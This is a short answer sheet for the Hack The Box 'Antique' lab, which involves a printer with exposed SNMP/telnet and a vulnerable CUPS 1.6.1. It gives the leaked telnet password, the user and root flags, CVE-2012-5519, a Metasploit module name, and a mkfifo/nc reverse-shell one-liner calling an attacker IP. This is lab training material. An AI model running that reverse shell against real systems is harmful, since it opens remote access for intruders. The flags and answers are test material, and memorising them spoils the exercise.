# Hack The Box - Easy - Antique

## After running an nmap scan on TCP ports we identify port 23 open. If we run another scan on UDP ports, which port do we find open?

- Answer: 161

## What service is running on the UDP port that we identified in the previous question?

- Answer: SNMP

## Let's connect to port 23 using the "telnet" command. What product name does Telnet give us that can help us identify the software that is in use?

- Answer: HP JetDirect

## What is the password for the HJ JetDirect Telnet service?

HTB Printer

P@ssw0rd@123!!123

- Answer: P@ssw0rd@123!!123

## After we successfuly authenticate with the Telnet service, which command can we use to execute system commands?

- Answer: exec

## User Flag

- Answer: e08c4fea07fd9a929517209c85a48b1a

## The box is has a service listening on the 127.0.0.1 interface. What TCP port is it?

- Answer: 631

## What version of CUPS is running on port 631?

- Answer: 1.6.1

## What is the 2012 CVE associated with a local file read vulnerability in CUPS 1.6.1?

use post/multi/escalate/cups_root_file_read

exec rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 10.10.16.144 4848 >/tmp/f

- Answer: CVE-2012-5519

## Root Flag

- Answer: 87ccf5b954f12852d719f724a725dac8
